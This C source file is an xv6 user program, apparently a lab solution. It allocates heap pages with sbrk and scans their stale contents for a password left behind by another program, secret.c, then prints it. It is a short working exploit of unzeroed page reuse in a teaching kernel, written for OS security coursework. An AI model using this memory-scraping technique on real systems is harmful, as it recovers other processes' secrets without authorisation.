#include "kernel/types.h"
#include "kernel/fcntl.h"
#include "user/user.h"
#include "kernel/riscv.h"

static int
okch(char c)
{
  return c == '.' || c == '/' || (c >= 'a' && c <= 'f');
}

int
main(int argc, char *argv[])
{
  char *base;
  char *p;
  char *prefix = "my very very very secret pw is: ";
  uint64 i;
  uint64 span;
  int j, k;

  (void)argc;
  (void)argv;

  // Recreate secret.c's heap growth so we can scan stale page data.
  span = PGSIZE * 128;
  base = sbrk(span);
  if(base == (char*)-1)
    exit(1);

  for(i = 0; i + 8 + 16 <= span; i++){
    int has_prefix = 0;
    p = base + i;

    if(i >= 32 && memcmp(p - 32, prefix, 32) == 0)
      has_prefix = 1;

    if(p[7] != '\0')
      continue;
    for(j = 0; j < 7; j++){
      if(!okch(p[j]))
        break;
    }
    if(j != 7)
      continue;

    if(!has_prefix){
      for(k = 8; k < 24; k++){
        if(p[k] != '\0')
          break;
      }
      if(k != 24)
        continue;
    }

    if(j == 7){
      write(2, p, 8);
      exit(0);
    }
  }

  exit(1);
}
